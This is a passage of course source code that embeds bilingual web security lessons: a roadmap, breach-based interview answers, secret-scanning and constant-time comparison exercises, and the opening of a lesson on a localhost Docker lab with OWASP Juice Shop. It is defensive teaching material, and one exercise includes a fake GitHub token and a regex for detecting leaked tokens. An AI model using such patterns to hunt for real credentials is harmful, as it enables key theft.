  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Chặng 1 · Nền tảng &amp; Chặn tấn công đầu vào (Mục 0 + Chương 1–2)</div><div class="lz-nsub">Dựng phòng lab Docker an toàn (<a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">0.1</a>), học mô hình hoá mối đe doạ trong 20 phút (<a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">0.2</a>), rồi làm chủ SQL/NoSQL/Command Injection (Ch 1) và XSS/DOMPurify/CSP (Ch 2). Ví dụ đời thường: chặn kẻ xấu gõ chữ lạ vào ô tìm kiếm hoặc bình luận để lừa cơ sở dữ liệu hay chạy mã trên trình duyệt người khác — mục tiêu là không bao giờ để dữ liệu người dùng biến thành mã thực thi.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Chặng 2 · Khoá chặt cửa ra vào &amp; Ranh giới trình duyệt (Chương 3–5)</div><div class="lz-nsub">Làm chủ OWASP số 1 Phân quyền hỏng (IDOR, RBAC, gán hàng loạt, tự động test phân quyền — Ch 3), Xác thực &amp; Phiên vững (bcrypt/argon2, cookie HttpOnly/SameSite, bẫy JWT, chống dò mật khẩu &amp; MFA — Ch 4), và Phòng thủ trình duyệt (CSRF, CORS, clickjacking, security headers — Ch 5). Ví dụ đời thường: chặn người dùng đổi <code>/orders/101</code> thành <code>/orders/102</code> để xem trộm hoá đơn người khác, bảo vệ phiên đăng nhập và ngăn trang giả mạo tự gửi form thay bạn (chưa cần hiểu các tên viết tắt này ngay bây giờ, mỗi chương sẽ dạy từ đầu).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chặng 3 · Khe hở máy chủ, Bí mật &amp; Chuỗi cung ứng (Chương 6–8)</div><div class="lz-nsub">Bịt các bẫy hậu trường: SSRF, tải tệp an toàn, phân tích XML/YAML/deserialize, ReDoS (Ch 6); giữ bí mật ngoài <code>.env</code>, lịch sử Git, ảnh Docker, log CI và gói JS frontend (Ch 7); và chuỗi cung ứng npm, gói độc, Dependabot &amp; SBOM (Ch 8). Ví dụ đời thường: ngăn tính năng tải ảnh từ URL lừa server đọc khoá đám mây nội bộ, chặn tệp kịch bản giả danh ảnh và bắt khoá API lọt trên Git hay gói npm độc (từng khái niệm đều được giảng từ con số 0 khi bạn tới chương đó).</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Chặng 4 · Vận hành, Rà soát mã &amp; Dự án cuối khoá (Chương 9–11)</div><div class="lz-nsub">Xây thói quen phát hiện và ứng phó: ghi log an toàn, phát hiện đột biến tấn công, xử lý sự cố, sao lưu ngoại tuyến (Ch 9); checklist Node + Next.js, máy quét ZAP/Semgrep/CodeQL và luyện phỏng vấn (Ch 10); rồi tự phá, vá, viết test và viết báo cáo cho 10 lỗ hổng ở Dự án cuối khoá (Ch 11). Ví dụ đời thường: nhìn ra làn sóng tấn công tự động trong log lúc 2 giờ sáng, review Pull Request theo checklist bảo mật và nộp bản báo cáo lỗ hổng chuẩn chỉnh.</div></div></div>
</div>

<h4>Nhịp 4 bước lặp lại cho mỗi bài (để học tới đâu đọng tới đó)</h4>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1 · 10 phút</span><span class="lz-t">Đọc &amp; vẽ ranh giới tin cậy</span><span class="lz-d">Chỉ ra dữ liệu chưa tin đi vào từ đâu và tài sản nào sẽ bị hại nếu chốt kiểm bị bỏ sót.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2 · 15 phút</span><span class="lz-t">Tự chạy &amp; phá cục bộ</span><span class="lz-d">Chạy script bài học hoặc lab Docker trên <code>127.0.0.1</code> để nhìn tận mắt lỗ hổng xảy ra.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3 · 15 phút</span><span class="lz-t">Tự vá &amp; chạy test xanh</span><span class="lz-d">Gõ đoạn vá đúng kỹ thuật, thử lại payload tấn công thấy bị chặn, rồi xác nhận test hồi quy xanh.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4 · Cuối chương</span><span class="lz-t">Lab + Mốc dự án + Quiz</span><span class="lz-d">Hoàn thành Lab và Quiz 8 câu tình huống cuối chương (ví dụ <code>0.3</code> / <code>0.4</code> ở Mục 0, và <code>x.5</code> / <code>x.6</code> từ Chương 1) để áp kiến thức vào dự án xuyên suốt của bạn.</span></div>
</div>

<h4>Chọn nhịp học theo tuần khớp với lịch hiện tại của bạn</h4>
<table>
  <thead>
    <tr><th>Tình huống hiện tại của bạn</th><th>Nhịp khuyến nghị</th><th>Cách học hiệu quả mà không bị quá tải</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Mới tinh từ con số 0</strong> (đang học đều các môn ở trường)</td><td>2 bài/tuần (~3–4 giờ/tuần)</td><td>Đi đúng thứ tự: 0.8 → 0.9 → 0.1 → 0.2 → Lab 0.3 → Quiz 0.4, rồi Ch 1 đến Ch 11. Tuyệt đối không bỏ qua bước tự chạy script demo.</td></tr>
    <tr><td><strong>Đang làm đồ án SWP391 hoặc web cá nhân chạy thật</strong></td><td>2–3 bài/tuần + soi ngay kho của mình</td><td>Giữ nguyên thứ tự chương, nhưng học xong chương nào áp ngay checklist chương đó vào repo của bạn — chú ý sớm Ch 1 (Injection), Ch 3 (Phân quyền), Ch 4 (Xác thực) và Ch 7 (Bí mật).</td></tr>
    <tr><td><strong>Chuẩn bị phỏng vấn OJT / Fresher trong 4–6 tuần tới</strong></td><td>3–4 bài/tuần (tập trung cốt lõi + Ch 10)</td><td>Hoàn thành chắc Chặng 1–2 cùng Ch 7–8, tự tập trả lời thành tiếng mục “Phỏng vấn viên sẽ hỏi” ở từng bài, và hoàn tất <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">Bài 10.4</a> trước tuần phỏng vấn.</td></tr>
  </tbody>
</table>

<p><strong>Cần biết trước khi bắt đầu:</strong> Bạn không cần có nền bảo mật từ trước — mọi khái niệm bảo mật trong khoá đều được giảng từ đầu. Tuy nhiên, để theo mượt các bài thực hành và phòng lab, bạn cần nắm <strong>Node.js / Express</strong> cơ bản (xem <a href="/courses/nodejs">Node.js</a>) và <strong>HTML / JavaScript</strong> cơ bản (<a href="/courses/web-foundations">Nền tảng Lập trình Web</a>), cùng <strong>Git</strong> cơ bản (<a href="/courses/git">Git &amp; GitHub</a>). Ngoài ra, bạn nên xem qua <a href="/courses/docker">Docker</a> trước <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a> (vì Bài 0.1 dựng app thực hành bằng Docker ngay lập tức) và xem trước <a href="/courses/authentication">Authentication</a> trước khi vào Chương 4.</p>
<p><strong>Các khoá đọc thêm trên web khi bạn muốn đào sâu:</strong> Khi muốn mở rộng thêm tay nghề ở các mảng kế cận song song hoặc sau khoá học, những khoá dưới đây nối khớp trực tiếp:</p>
<ul>
  <li><a href="/courses/git">Git &amp; GitHub</a> — đọc thêm song song Chương 7 khi xử lý dọn lịch sử Git và thiết lập bảo vệ nhánh.</li>
  <li><a href="/courses/docker">Docker</a> — đọc thêm song song Bài 0.1 và Chương 7 để chạy lab cục bộ gọn gàng và giữ bí mật ngoài các tầng ảnh.</li>
  <li><a href="/courses/authentication">Authentication</a> — đào sâu song song Chương 4 về OAuth 2.0, OIDC, phiên đăng nhập và passkey.</li>
  <li><a href="/courses/threat-modeling">Threat Modeling &amp; Secure Design</a> — đào sâu sau Bài 0.2 về STRIDE và thiết kế kiến trúc an toàn.</li>
  <li><a href="/courses/devsecops">DevSecOps: Security in CI/CD</a> &amp; <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a> — bước nâng cao tự nhiên sau Chương 8–10 khi tự động hoá máy quét và xử lý sự cố ngoài production.</li>
  <li><a href="/courses/nodejs">Node.js</a> &amp; <a href="/courses/spring-boot">Spring Boot</a> — củng cố hai nền tảng backend chính để các mẫu code an toàn thành phản xạ tự nhiên.</li>
</ul>

<h3>Ở công ty làm thế nào</h3>
<p>Các đội kỹ thuật giàu kinh nghiệm hiểu rằng con người sớm muộn cũng có lúc sơ suất — quên thêm một dòng vào <code>.gitignore</code>, bỏ sót một bản vá hay lọt một ca biên trong OAuth. Thay vì chỉ dặn nhau “cẩn thận hơn nhé”, họ dựng <strong>hàng rào tự động và quy trình ứng phó rõ ràng</strong> quanh năm thói quen:</p>
<ol>
  <li><strong>Chặn bí mật trước khi rời khỏi máy lập trình viên:</strong> cài hook trước khi commit (như <code>gitleaks</code>) kết hợp GitHub Push Protection để chặn ngay những commit khớp mẫu khoá API trước cả khi lệnh push hoàn tất.</li>
  <li><strong>Tách biệt cấu hình lúc build với bí mật lúc chạy:</strong> CI đóng gói một ảnh Docker sạch không chứa bí mật; bí mật chỉ được bơm vào lúc container khởi động từ secret manager (trình quản lý bí mật) hoặc biến môi trường bảo vệ, nên xoay khoá chỉ cần khởi động lại chứ không phải sửa code gấp.</li>
  <li><strong>Tự động hoá rà soát thư viện kèm hạn mức xử lý (SLA):</strong> Dependabot hoặc Renovate tự mở Pull Request cập nhật, và mọi CVE nghiêm trọng ở framework tiếp xúc Internet (kiểu Struts của Equifax hay Log4Shell) đều được ưu tiên vá khẩn thay vì để tồn đọng hàng tháng trời.</li>
  <li><strong>Viết tổng kết sự cố không đổ lỗi (blameless post-mortem):</strong> mỗi khi bắt được lỗi hoặc suýt gặp sự cố (kể cả phát hiện lúc review code như Sự cố 2 ở trên), đội ngũ ghi lại ngắn gọn — <em>triệu chứng, nguyên nhân gốc, cách sửa, bài test hồi quy đã thêm, bài học rút ra</em> — để cả đội không bao giờ dẫm lại cùng một vết xe đổ.</li>
  <li><strong>Chạy runbook khi lộ khoá (quy trình xử lý lúc bí mật đã lọt ra ngoài):</strong> thu hồi khoá bị lộ → xoay sang khoá mới → tra log sử dụng phía nhà cung cấp trong toàn bộ khoảng thời gian lộ → đánh giá xem dữ liệu nào đã bị đọc hoặc chỉnh sửa → dọn lịch sử Git → viết post-mortem. Ngoài ra, lưu ý nghĩa vụ thông báo cho người dùng hoặc cơ quan quản lý nếu có dữ liệu cá nhân bị lộ (như vụ Equifax hay Uber), tuyệt đối không giấu sự cố.</li>
</ol>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>“Em hãy kể một vụ lộ lọt bảo mật web nổi tiếng ngoài thực tế và rút ra bài học kỹ thuật cho lập trình viên.”</strong><br><em>Khung trả lời gọn, ăn điểm:</em> Có thể nêu <strong>Equifax (2017, CVE-2017-5638)</strong> hoặc <strong>Log4Shell (2021, CVE-2021-44228)</strong>. Equifax để sót một cổng web dùng Apache Struts 2 chưa vá lỗi RCE suốt hơn hai tháng trong khi chứng chỉ giám sát TLS hết hạn làm mù cảnh báo, lộ dữ liệu khoảng 147 triệu người dùng. Còn Log4Shell cho thấy ngay cả một <em>thư viện phụ thuộc bắc cầu</em> (gói ghi log được kéo vào gián tiếp) cũng có thể biến HTTP header chưa tin thành RCE. Bài học: luôn kiểm kê đầy đủ thư viện/SBOM, vá CVE nghiêm trọng nhanh và kiểm tra hệ thống giám sát có hoạt động thật hay không.</li>
  <li><strong>“Vì sao không nên so sánh API key, token nội bộ hay chữ ký webhook bằng <code>===</code>? Trong Node.js hoặc Java em làm thế nào?”</strong><br><em>Khung trả lời gọn, ăn điểm:</em> Toán tử <code>===</code> dừng ngay ở ký tự đầu tiên khác nhau, tạo ra chênh lệch thời gian cực nhỏ (kênh kề thời gian — timing side-channel) giúp kẻ tấn công đo thống kê để đoán dần từng byte bí mật. Cách đúng là dùng phép so sánh theo thời gian hằng: bên Node.js chuyển cả hai sang <code>Buffer</code> UTF-8, kiểm độ dài byte bằng nhau trước (tránh ném <code>RangeError</code>), rồi gọi <code>crypto.timingSafeEqual(a, b)</code>; bên Java/Spring Boot dùng <code>MessageDigest.isEqual(a, b)</code>. Lưu ý quan trọng: cả hai hàm đều chỉ thời gian hằng <em>khi độ dài bằng nhau</em> — trả <code>false</code> sớm khi khác độ dài vẫn có thể làm lộ độ dài bí mật, nên token nên có độ dài cố định hoặc băm SHA-256 / HMAC cả hai đầu vào trước khi so.</li>
  <li><strong>“Ứng dụng Next.js của em cần gọi một API trả phí bên thứ ba. Vì sao không được đặt khoá vào <code>NEXT_PUBLIC_API_KEY</code>, và kiến trúc đúng là gì?”</strong><br><em>Khung trả lời gọn, ăn điểm:</em> Mọi biến có tiền tố <code>NEXT_PUBLIC_</code> đều bị nhúng trực tiếp vào gói JavaScript công khai gửi xuống trình duyệt — ai mở DevTools cũng chép được khoá để dùng chùa hạn mức/tiền của mình, và mỗi lần đổi khoá lại phải build lại toàn bộ frontend. Kiến trúc đúng là tạo một tuyến proxy phía backend (ví dụ <code>/api/v1/gifs</code>), giữ khoá thuần tuý trong biến môi trường lúc chạy ở server để xoay khoá nhẹ nhàng bằng cách khởi động lại container — <em>đồng thời</em> bảo vệ chính tuyến proxy khỏi bị gọi hàng loạt bằng rate limit (như <code>express-rate-limit</code>), yêu cầu đăng nhập nếu có thể, giới hạn chặt tham số <code>q</code>, thêm cache ở server (Map/Redis) và đặt hạn mức chi tiêu/cảnh báo ở phía nhà cung cấp. Cuối cùng, khoá đã từng nằm trong gói JS công khai thì coi như đã lộ, phải thu hồi và xoay ngay, đừng chỉ chuyển sang proxy.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
  <li>Lưu Demo 1 thành tệp <code>01-lo-khoa-va-proxy.mjs</code> và chạy <code>node 01-lo-khoa-va-proxy.mjs</code>. Thêm một dòng thứ tư vào mảng <code>leakedCommitDiff</code> chứa một token GitHub giả dạng <code>+GITHUB_TOKEN=ghp_1234567890abcdefghijklmnop</code>, đồng thời thêm một luật tương ứng vào mảng <code>secretPatterns</code> (mẫu <code>/ghp_[A-Za-z0-9]{20,}/</code>). Chạy lại và xác nhận luật mới in ra dòng <code>[ALERT]</code>.</li>
  <li>Lưu Demo 2 thành tệp <code>02-so-bi-mat-va-oauth.mjs</code> và chạy <code>node 02-so-bi-mat-va-oauth.mjs</code>. Thử thêm một ca thứ hai cho tài khoản <strong>đã xác thực email từ trước</strong> (<code>emailVerified: true</code>) trước khi đăng nhập Google: kiểm tra để chắc chắn <code>mergeOAuthSafe</code> vẫn giữ nguyên mật khẩu hợp lệ của chủ thật trong khi vẫn xoá mật khẩu ở tài khoản chưa xác thực.</li>
  <li>Lưu Demo 3 thành tệp <code>03-kiem-tra-loi-sinh-vien.mjs</code> và chạy <code>node --test --test-reporter=spec 03-kiem-tra-loi-sinh-vien.mjs</code>. Thử cố tình bỏ dòng <code>if (a.length !== b.length) return false;</code> trong hàm <code>safeTokenEqual</code>, chạy lại test để thấy ca <code>'short'</code> báo đỏ với lỗi <code>RangeError</code>, sau đó khôi phục dòng kiểm độ dài và xác nhận cả 3 test xanh lại.</li>
  <li>Kiểm tra một kho Git cục bộ của chính bạn (chỉ trên máy bạn): mở <code>.gitignore</code> xác nhận đã có dòng <code>.env</code>, và ghi ra sổ tay nhịp học theo tuần bạn chọn từ bảng phía trên (ngày mục tiêu xong Chặng 1 + số giờ học mỗi tuần).</li>
</ol>
<p><strong>Đạt khi:</strong> tệp <code>01-lo-khoa-va-proxy.mjs</code> sau khi sửa in đủ 4 dòng <code>[ALERT]</code> gồm cả mẫu token GitHub, <code>02-so-bi-mat-va-oauth.mjs</code> phân biệt rõ gộp OAuth vào tài khoản đã và chưa xác thực, <code>03-kiem-tra-loi-sinh-vien.mjs</code> báo đỏ khi bỏ dòng kiểm độ dài và xanh lại (<code>pass 3, fail 0</code>) khi khôi phục, đồng thời <code>.gitignore</code> của dự án cá nhân đã chặn <code>.env</code>.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">CVE (Common Vulnerabilities and Exposures — mã định danh lỗ hổng)</span><span class="v">Mã chuẩn toàn cầu cấp cho từng lỗ hổng bảo mật đã công bố (ví dụ CVE-2017-5638 của Equifax/Struts hay CVE-2021-44228 của Log4Shell).</span></div>
  <div class="kv"><span class="k">CVSS (Common Vulnerability Scoring System — thang điểm mức độ lỗ hổng)</span><span class="v">Hệ thống mở chấm mức độ nguy hiểm của lỗ hổng từ 0.0 đến 10.0 để đội kỹ thuật ưu tiên vá (Log4Shell đạt 10.0).</span></div>
  <div class="kv"><span class="k">RCE (Remote Code Execution — thực thi mã từ xa)</span><span class="v">Nhóm lỗ hổng cực nghiêm trọng cho phép kẻ tấn công qua mạng chạy mã hoặc lệnh hệ điều hành tuỳ ý trên máy chủ mục tiêu.</span></div>
  <div class="kv"><span class="k">Transitive dependency (thư viện phụ thuộc bắc cầu)</span><span class="v">Thư viện bạn không tự tay cài trực tiếp nhưng được kéo vào ngầm vì một gói phụ thuộc trực tiếp của bạn cần tới nó.</span></div>
  <div class="kv"><span class="k">Secret scanning (quét bí mật tự động)</span><span class="v">Cơ chế tự động rà mã nguồn, commit Git hoặc log CI bằng luật mẫu và độ ngẫu nhiên để bắt khoá API và mật khẩu bị lọt.</span></div>
  <div class="kv"><span class="k">Key rotation (xoay khoá)</span><span class="v">Thu hồi khoá API hoặc mật khẩu đã lộ/cũ và thay bằng giá trị mới tạo ngẫu nhiên để khoá cũ lập tức vô hiệu.</span></div>
  <div class="kv"><span class="k">Pre-account hijacking (chiếm tài khoản từ trước)</span><span class="v">Kiểu tấn công kẻ xấu đăng ký trước bằng email nạn nhân rồi chiếm quyền truy cập khi nạn nhân đăng nhập OAuth và ứng dụng gộp tài khoản thiếu an toàn.</span></div>
  <div class="kv"><span class="k">Constant-time comparison (so sánh theo thời gian hằng)</span><span class="v">So sánh hai chuỗi bí mật cùng độ dài trong khoảng thời gian không đổi bất kể byte sai nằm ở đâu (dùng <code>crypto.timingSafeEqual</code> hoặc <code>MessageDigest.isEqual</code>; đi kèm token độ dài cố định hoặc băm SHA-256/HMAC để tránh lộ độ dài).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Các vụ lộ lọt chấn động như Equifax (2017, CVE-2017-5638), Log4Shell (2021, CVE-2021-44228) hay Uber (2016) không cần chiêu trò kỳ bí — chúng bắt nguồn từ thư viện quên vá, giám sát bị mù, thiếu MFA và thông tin đăng nhập để trong kho Git.</li>
  <li>Dự án sinh viên chạy thật cũng gặp đúng các họ lỗi đó: nhúng khoá API vào gói <code>NEXT_PUBLIC_*</code>, gộp OAuth vào tài khoản chưa xác thực mà không xoá mật khẩu cũ, so bí mật bằng <code>===</code> và dùng bộ nhớ đệm quyền riêng tư bị cũ.</li>
  <li>Hễ bí mật đã từng đẩy lên GitHub hay nằm trong gói JS công khai, xoá tệp hay chỉ chuyển sang proxy là chưa đủ — phải <strong>thu hồi và xoay khoá trước tiên</strong>, tra log sử dụng, dọn lịch sử Git và bật quét bí mật tự động.</li>
  <li>Proxy backend giữ khoá API bên thứ ba trên server (kèm rate limit, xác thực, kiểm tham số và cache ở server); <code>crypto.timingSafeEqual</code> (Node) và <code>MessageDigest.isEqual</code> (Java) so sánh thời gian hằng khi hai chuỗi cùng độ dài.</li>
  <li>Đi theo lộ trình 4 chặng (Nền tảng &amp; Đầu vào → Cửa ra vào &amp; Trình duyệt → Máy chủ &amp; Chuỗi cung ứng → Vận hành &amp; Dự án cuối khoá) và nhịp 4 bước mỗi bài (Đọc → Phá cục bộ → Vá &amp; test → Mốc dự án &amp; Quiz) giúp bạn tích luỹ tay nghề thật mà không lạc hướng.</li>
  <li>Bước tiếp theo: <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a> sẽ dựng phòng thí nghiệm Docker cô lập ngay trên <code>127.0.0.1</code> để bạn bắt tay thực hành xuyên suốt cả khoá.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Bài kế tiếp · 0.1 — Phòng thí nghiệm an toàn: app cố ý có lỗ trong Docker</span><span class="lc-sub">Dựng OWASP Juice Shop thuần cục bộ trên localhost và nắm quy tắc an toàn khi thực hành bảo mật.</span></span>
</a>
<a class="link-card" href="https://nvd.nist.gov/" target="_blank" rel="noopener">
  <span class="lc-ico">🗂️</span>
  <span class="lc-body"><span class="lc-title">NIST National Vulnerability Database (NVD)</span><span class="lc-sub">Tra cứu hồ sơ chính thức cho CVE-2017-5638 (Equifax/Struts) và CVE-2021-44228 (Log4Shell) kèm điểm CVSS và khuyến cáo từ nhà phát hành.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 — Trang dự án chính thức</span><span class="lc-sub">Đối chiếu cách A03:2025 Lỗi chuỗi cung ứng, A07:2025 Lỗi xác thực và A09:2025 Lỗi log/cảnh báo gắn với các vụ lộ lọt thật.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cheat Sheet Series</span><span class="lc-sub">Bộ cẩm nang thực chiến cho quản lý bí mật, kiểm soát thư viện phụ thuộc, xác thực và ghi log an toàn.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy</span><span class="lc-sub">Phòng lab tương tác miễn phí cực tốt để luyện thêm song song với từng chặng của khoá học này.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/advanced/best-practice-security.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">Express.js — Production Security Best Practices</span><span class="lc-sub">Checklist tăng cứng chính thức cho backend Node.js/Express gồm rà soát phụ thuộc và cấu hình mặc định an toàn.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/index.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Tài liệu tham khảo Spring Security</span><span class="lc-sub">Tài liệu bảo mật chính thức cho lập trình viên Java/Spring Boot về xác thực, phân quyền và header bảo mật.</span></span>
</a>
<a class="link-card" href="/courses/git">
  <span class="lc-ico">🌿</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan · Git &amp; GitHub</span><span class="lc-sub">Học kèm Chương 7 khi cần nắm chắc <code>.gitignore</code>, dọn lịch sử Git và bảo vệ kho mã.</span></span>
</a>
<a class="link-card" href="/courses/devsecops">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan · DevSecOps: Security in CI/CD</span><span class="lc-sub">Tự động hoá quét bí mật, kiểm thư viện và đặt cổng kiểm tra bảo mật ở mọi Pull Request.</span></span>
</a>
<a class="link-card" href="/courses/incident-response">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan · Incident Response &amp; SRE On-call</span><span class="lc-sub">Đào sâu quy trình xử lý cảnh báo production, xoay khoá dưới áp lực và viết post-mortem không đổ lỗi.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.1 — A safe lab: a deliberately vulnerable app in Docker|||0.1 — Phòng thí nghiệm an toàn: app cố ý có lỗ trong Docker",
      slug: "sec-0-1-phong-thi-nghiem",
      type: "LESSON",
      isFreePreview: true,
      description: "Dựng phòng thí nghiệm bảo mật cô lập trên 127.0.0.1 với OWASP Juice Shop trong Docker, mini-lab Node.js chạy ngay không cần cài gói, luật chơi an toàn và bộ kiểm tra tự động.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Lesson 0.1 · Safe lab</span>
<h2>Build a safe local lab in Docker before running a single exploit</h2>
<p class="lead">Reading about SQL injection or broken access control without ever running a payload is like reading a swimming book on dry land: the concepts fade within a week. Yet testing attack payloads against a live website you do not own — or even against your own production VPS — can break the law or expose your real users. In this lesson, you will build a safe, isolated local security lab on <code>127.0.0.1</code> using <strong>OWASP Juice Shop</strong> inside a hardened Docker container plus a zero-Docker Node.js mini-lab, and lock down the safety rules that govern every remaining chapter in this course.</p>
<p>In <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a> and <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Start here (2/2)</a>, you built the five-layer mental model and studied documented breaches. Right after this lesson, you will practice 20-minute threat modelling in <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Lesson 0.2</a>, finish Section 0 in <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a>, and carry this exact lab workflow into Chapters 1–11.</p>

<h3>Why you need a dedicated lab — the fume-hood analogy and lessons from a real student project</h3>
<p>Think of a chemistry student learning how reactive chemicals behave. You never test an unpredictable mixture on your dining table at home (your production VPS) or throw it over your neighbour's fence (someone else's website). You work inside a <strong>laboratory fume hood</strong>: a sealed glass enclosure with dedicated ventilation, synthetic test samples, and a clean reset after every experiment. A local Docker security lab is your software fume hood.</p>
<p>A local lab is not only for practicing attacks from tutorials. In real backend engineering, it is how you safely <strong>reproduce a suspected vulnerability</strong>, prove why it matters, write a patch, and verify that automated tests block it — without ever touching production user data.</p>
<div class="note-ct"><strong>Two real lessons from a live student production project:</strong>
<ul>
  <li><strong>Incident A (14/11/2026 — presigned object-storage upload flaws):</strong> Two upload flows signed the raw <code>Content-Type</code> declared by the client (allowing active HTML/SVG/JS files to be uploaded under the media domain), and a completion route accepted a video storage key belonging to another user. Both flaws were caught and reproduced safely inside a <strong>local MinIO lab</strong> before any exploitation was observed in production, patched cleanly, and locked with automated permission tests.</li>
  <li><strong>Incident B (13/11/2026 — stale presence privacy after blocking):</strong> When user A blocked user B mid-session and later closed the app, B still received an "A went offline" event because the disconnect handler used an audience list cached when the socket first connected. That privacy leak was also uncovered by <strong>reconstructing the scenario in a local Socket.IO lab</strong>, then fixed with fresh checks on disconnect and unit tests.</li>
</ul>
<p>Notice the pattern: having a fast, isolated local lab lets you hunt down real security bugs <em>before</em> attackers do.</p>
</div>

<p>Every chapter from Chapter 1 (Injection) through Chapter 11 (Capstone) follows the same five-step hands-on loop inside your local lab:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1 · Launch</span><span class="lz-t">Start a clean local target</span><span class="lz-d">Run a deliberately vulnerable app bound strictly to <code>127.0.0.1</code> with fake seed data and zero access to your host files.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2 · Observe</span><span class="lz-t">Trace normal traffic first</span><span class="lz-d">Use browser DevTools or <code>curl</code> to inspect normal requests, cookies, headers, and JSON responses before trying anything unusual.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3 · Break</span><span class="lz-t">Reproduce the flaw locally</span><span class="lz-d">Send a controlled test payload to <code>127.0.0.1</code> so you see with your own eyes <em>why</em> the bug happens.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4 · Patch</span><span class="lz-t">Fix the root cause in code</span><span class="lz-d">Replace unsafe string concatenation, missing ownership checks, or exposed debug routes with proper server-side controls.</span></div>
  <div class="lz-step"><span class="lz-k">Step 5 · Verify</span><span class="lz-t">Lock with tests &amp; tear down</span><span class="lz-d">Run automated regression tests proving the attack now fails, then remove the container cleanly (<code>--rm</code> / <code>docker compose down</code>).</span></div>
</div>

<p>You do not have to rely on just one practice target. Depending on whether you have Docker running, want a modern Node.js stack, or want to practice Spring Boot / Java, four legal practice environments complement each other:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Local Node.js Mini-Labs (used directly in every lesson)</div><div class="lz-nsub">Tiny self-contained scripts running in Node.js 22.13+ with built-in <code>node:sqlite</code> and <code>node:test</code>. Zero Docker or npm install required, instant break-patch-test cycle.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">OWASP Juice Shop (Docker on <code>127.0.0.1:3000</code>)</div><div class="lz-nsub">Official OWASP flagship deliberately vulnerable shop written in Node.js, Express, Angular (TypeScript), and SQLite — matching your real JavaScript/TypeScript stack closely.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">OWASP WebGoat (Docker on <code>127.0.0.1:8080</code>)</div><div class="lz-nsub">Official OWASP guided vulnerable app written in Java / Spring Boot — ideal companion when you want to see injection, access control, and JWT bugs in Spring.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">PortSwigger Web Security Academy (hosted online labs)</div><div class="lz-nsub">Free, authorized browser-based labs run in isolated cloud sandboxes by the makers of Burp Suite — zero local setup and great for deep-dive practice alongside this course.</div></div></div>
</div>

<table>
  <thead>
    <tr><th>Practice environment</th><th>Tech stack</th><th>Needs Docker?</th><th>Best used for</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Course Node.js Mini-Labs</strong></td><td>Node.js 22.13+ (<code>node:sqlite</code>, <code>node:crypto</code>, <code>node:test</code>)</td><td>No</td><td>Reading exact vulnerable lines, patching the root cause by hand, and writing regression tests</td></tr>
    <tr><td><strong>OWASP Juice Shop</strong></td><td>Node.js, Express, Angular, SQLite</td><td>Recommended</td><td>Exploring a full realistic SPA + REST API, DevTools inspection, Score Board challenges</td></tr>
    <tr><td><strong>OWASP WebGoat</strong></td><td>Java, Spring Boot</td><td>Recommended</td><td>Practicing vulnerabilities in the Spring Boot / Java ecosystem</td></tr>
